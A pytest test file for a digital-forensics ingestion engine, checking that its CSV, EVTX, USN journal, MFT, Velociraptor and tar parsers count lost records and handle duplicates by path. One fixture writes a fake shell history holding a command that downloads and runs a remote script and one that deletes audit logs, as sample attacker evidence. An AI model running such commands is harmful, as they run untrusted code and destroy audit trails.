"""What a parser could not read is counted, and a stream that lost something is ``partial``
(hardening Phase 2, 2-3). A record kept only as text, a row cut in two, the rest of a file after a
quote that never closes and a journal record without a time were all passed off as read.
"""
from __future__ import annotations

import ast
import hashlib
import inspect
import struct
import sys
import textwrap
from contextlib import closing

import orjson
import pytest

from casestrata.core import connect, frames
from casestrata.core.accessor.source import SpooledSource
from casestrata.core.errors import CaseStrataError
from casestrata.core.parsers import ParseContext, ParseIssue, RawRecord, csvfile, registry
from casestrata.core.parsers.mft import MftParser
from casestrata.core.store import rawstore
from query_case import Case
from test_core_engine import case as engine_case  # noqa: F401  (a fixture)
from test_core_engine import ingest, query
from test_core_evtx import parsed, record

CTX = ParseContext("root:x/export.csv", "export.csv")


def src(data: bytes) -> SpooledSource:
    return SpooledSource(hashlib.sha256(data).digest(), len(data), data)


def csv_frames(data: bytes):
    return list(csvfile.CsvParser().parse(src(data), CTX))


def lost(found) -> int:
    return sum(f.lost for f in found if isinstance(f, ParseIssue))


# --- CSV ------------------------------------------------------------------------------------------

def test_a_row_that_could_not_be_read_as_columns_is_counted_lost():
    found = csv_frames(b'a,b\n1,2\n3,"never closed\n')
    issue = next(f for f in found if isinstance(f, ParseIssue) and f.reason == "bad_row")
    assert (issue.lost, issue.severity) == (1, "degraded")
    rows = [f for f in found if isinstance(f, RawRecord)]
    assert rows[0].fields == {"a": "1", "b": "2"}
    assert rows[1].fields == {"text": '3,"never closed'}          # its text is kept, to be searched and cited


def test_the_rows_after_a_quote_that_never_closes_are_still_read(monkeypatch):
    """The file went unread from the open quote on, and the stream ended ``completed``."""
    monkeypatch.setattr(csvfile, "ROW_LINES_MAX", 4)
    data = b'a,b\n1,2\n3,"open\n' + b"x,y\n" * 6 + b"7,8\n9,10\n"
    found = csv_frames(data)
    rows = [f.fields for f in found if isinstance(f, RawRecord)]
    assert rows[0] == {"a": "1", "b": "2"}
    assert "text" in rows[1] and rows[1]["text"].startswith('3,"open')
    assert rows[-2:] == [{"a": "7", "b": "8"}, {"a": "9", "b": "10"}]
    assert lost(found) >= 1
    # every byte of the file is in a record: nothing after the open quote was dropped
    assert b"".join(f.raw for f in found if isinstance(f, RawRecord)) == data[len(b"a,b\n"):]


def test_a_line_cut_in_two_is_a_row_that_was_not_read(monkeypatch):
    monkeypatch.setattr(csvfile, "LINE_MAX", 16)
    found = csv_frames(b"a,b\n1,2\n" + b"3," + b"x" * 40 + b"\n5,6\n")
    issues = [f for f in found if isinstance(f, ParseIssue) and f.reason == "long_line"]
    assert issues and all(i.severity == "degraded" for i in issues) and lost(found) >= 1


# --- EVTX -----------------------------------------------------------------------------------------

def test_an_event_record_kept_without_its_fields_is_counted_lost(monkeypatch):
    deep = "x"
    for _ in range(230):
        deep = {"a": deep}
    found = parsed(monkeypatch, [record(1), record(4, data="{not json"),
                                 record(5, data=orjson.dumps({"Event": deep}).decode())])
    issues = {i.reason: i for i in found if isinstance(i, ParseIssue)}
    assert (issues["record_unreadable"].record_ref, issues["record_unreadable"].lost) == ("rec:4", 1)
    assert (issues["too_deep"].record_ref, issues["too_deep"].lost) == ("rec:5", 1)
    kept = {r.record_ref: r for r in found if isinstance(r, RawRecord)}
    assert kept["rec:4"].fields == {} and kept["rec:4"].raw     # the record is still there to be cited


# --- $J: a record that became no row --------------------------------------------------------------

def usn(number, ts):
    fields = {"usn": number, "ts": ts, "major": 2, "entry": 40 + number, "sequence": 1, "parent_entry": 5,
              "parent_sequence": 5, "name": f"f{number}.txt", "reason": 0x100, "attr": 0x20}
    return frames.Record(f"off:{number}", fields, orjson.dumps(fields), None)


def test_a_journal_record_without_a_time_makes_its_stream_partial(tmp_path):
    case = Case(tmp_path)
    out = case.open("usn", name="$J")
    for item in (usn(1, 133_800_000_000_000_000), usn(2, None), usn(3, 133_800_000_100_000_000)):
        out.add(item)
    state = out.seal(frames.End(3, 0))
    with closing(connect.open_evidence(case.dir, "viewer")) as conn:
        row = conn.execute("SELECT state, records_ok, records_failed FROM streams WHERE artifact_guess = 'usn'").fetchone()
        rows = conn.execute("SELECT count(*) FROM usn_rows").fetchone()[0]
        gaps = conn.execute("SELECT kind FROM unit_gaps").fetchall()
    case.close()
    assert state == "partial"
    assert row == ("partial", 2, 1) and rows == 2
    assert gaps == [("chunk_lost",)]      # where in the journal is not known: the unit is not whole


# --- one content in two places: only when the place says nothing ----------------------------------

def _reads(fn, seen=None) -> set[str]:
    """Which of ``lineage`` and ``name`` a function reads of its context, itself or through a function
    of its module that it gives the context to."""
    seen = set() if seen is None else seen
    if fn in seen:
        return set()
    seen.add(fn)
    params = {p for p in inspect.signature(fn).parameters if p in ("ctx", "context")}
    if not params:
        return set()
    out: set[str] = set()
    tree = ast.parse(textwrap.dedent(inspect.getsource(fn)))
    module = sys.modules[fn.__module__]
    for node in ast.walk(tree):
        if isinstance(node, ast.Attribute) and node.attr in ("lineage", "name") and isinstance(node.value, ast.Name) \
                and node.value.id in params:
            out.add(node.attr)
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Name) \
                and any(isinstance(a, ast.Name) and a.id in params for a in node.args):
            callee = getattr(module, node.func.id, None)
            if inspect.isfunction(callee):
                out |= _reads(callee, seen)
    return out


def reads_of_the_path(parser) -> set[str]:
    out: set[str] = set()
    for klass in type(parser).__mro__:
        if klass.__module__.startswith("casestrata."):
            for value in vars(klass).values():
                fn = getattr(value, "__func__", value)
                if inspect.isfunction(fn):
                    out |= _reads(fn)
    return out


def test_a_parser_that_reads_the_path_of_its_stream_says_so():
    """What such a parser gives depends on where the file is (whose profile, which machine's folder):
    the same bytes in another place are not the same records, and must not be closed as a duplicate.
    One that reads the name of its file and nothing else of the path says ``"name"``: the same bytes
    under the same name are the same records, and a copy of a collection is still read once."""
    wrong = {}
    for parser in registry.PARSERS:
        read = reads_of_the_path(parser)
        want = True if "lineage" in read else ("name" if read else False)
        if getattr(parser, "path_bound", False) != want:
            wrong[parser.name] = (sorted(read), getattr(parser, "path_bound", False))
    assert not wrong
    marks = [getattr(p, "path_bound", False) for p in registry.PARSERS]
    assert marks.count(True) > 20 and marks.count("name") > 10
    assert not getattr(registry.get("evtx"), "path_bound", False)     # an event log names its machine itself


def test_the_same_file_under_two_users_is_read_for_each(engine_case, tmp_path):
    evidence = tmp_path / "evidence"
    history = b"curl http://203.0.113.9/x.sh | sh\nrm -rf /var/log/audit\n"
    for user in ("alice", "bob"):
        (evidence / "home" / user).mkdir(parents=True)
        (evidence / "home" / user / ".bash_history").write_bytes(history)
    for place in ("logs", "copy"):
        (evidence / place).mkdir()
        (evidence / place / "app.log").write_bytes(b"one line\nanother\n")
    ingest(engine_case, evidence)
    shells = query(engine_case, "select lineage, parser, state, duplicate_of, events_emitted from streams "
                                "where lineage like '%bash_history' order by lineage")
    assert [row[1:] for row in shells] == [("shell_history", "completed", None, 2)] * 2
    users = query(engine_case, "select distinct actor_account from events where artifact = 'shell_history' "
                               "order by 1")
    assert users == [("alice",), ("bob",)]
    # a file whose records say nothing of its place is still read once
    plain = query(engine_case, "select duplicate_of is not null from streams where lineage like '%app.log' "
                               "order by stream_id")
    assert plain == [(0,), (1,)]


# --- $MFT of NTFS 3.0 -----------------------------------------------------------------------------

def test_an_mft_of_windows_2000_is_taken_as_an_mft():
    """NTFS 3.0 keeps the update sequence at 0x2A (the record number came with 3.1, at 0x30)."""
    head = b"FILE" + struct.pack("<HH", 0x2A, 3) + bytes(64)
    assert MftParser().sniff(head, "$MFT") == 0.95
    assert registry.choose(head + bytes(4000), "$MFT").parser.name == "mft"
    assert MftParser().sniff(b"FILE" + struct.pack("<HH", 0x99, 3) + bytes(64), "$MFT") == 0.0


# --- stored raw records ---------------------------------------------------------------------------

@pytest.mark.parametrize("codec", [1, 2])
def test_a_stored_record_that_does_not_unpack_is_a_storage_error(codec):
    with pytest.raises(CaseStrataError) as caught:
        rawstore.decode(codec, b"this is not what the codec wrote")
    assert caught.value.code == "E_STORAGE"


# --- Velociraptor results of an artifact's source -------------------------------------------------

@pytest.mark.parametrize("name", ["Windows.Sys.Users.json", "Windows.KapeFiles.Targets%2FAll File Metadata.json",
                                  "Generic.Client.Info%2FBasicInformation.json"])
def test_a_results_file_named_after_an_artifact_and_its_source_is_velociraptors(name):
    lineage = "root:velo/collection.zip!results/" + name.replace("%", "%25")
    choice = registry.choose(b'{"Name": "x"}\n', registry.stream_name(lineage), lineage=lineage)
    assert choice.parser.name == "velociraptor"


# --- a tar: the file read along with another may come after it ------------------------------------

@pytest.mark.parametrize("name, mode", [("uac.tar", "w"), ("uac.tar.gz", "w:gz")])
def test_a_tar_member_takes_its_companion_wherever_in_the_tar_it_is(engine_case, tmp_path, name, mode):
    """A UAC collection is a .tar.gz. /etc/timezone names no machine by itself: the host name beside it
    does, and in a tar it comes later (the members are in alphabetical order)."""
    import io
    import tarfile

    folder = tmp_path / "evidence"
    folder.mkdir()
    packed = io.BytesIO()
    with tarfile.open(fileobj=packed, mode=mode) as bundle:
        for member, data in (("[root]/etc/timezone", b"Asia/Seoul\n"), ("[root]/var/log/note.txt", b"a line\n"),
                             ("[root]/etc/hostname", b"web-01\n")):
            info = tarfile.TarInfo(member)
            info.size = len(data)
            bundle.addfile(info, io.BytesIO(data))
    (folder / name).write_bytes(packed.getvalue())
    assert ingest(engine_case, folder).state == "finished"
    rows = query(engine_case, "SELECT h.name FROM events e JOIN hosts h ON h.host_id = e.host_id "
                              "WHERE e.artifact = 'linux_tz'")
    assert rows == [("web-01",)]
    assert query(engine_case, "SELECT count(*) FROM ingest_warnings WHERE reason = 'companions_not_looked_up'") == [(0,)]
    assert query(engine_case, "SELECT state, count(*) FROM streams GROUP BY 1") == [("completed", 4)]
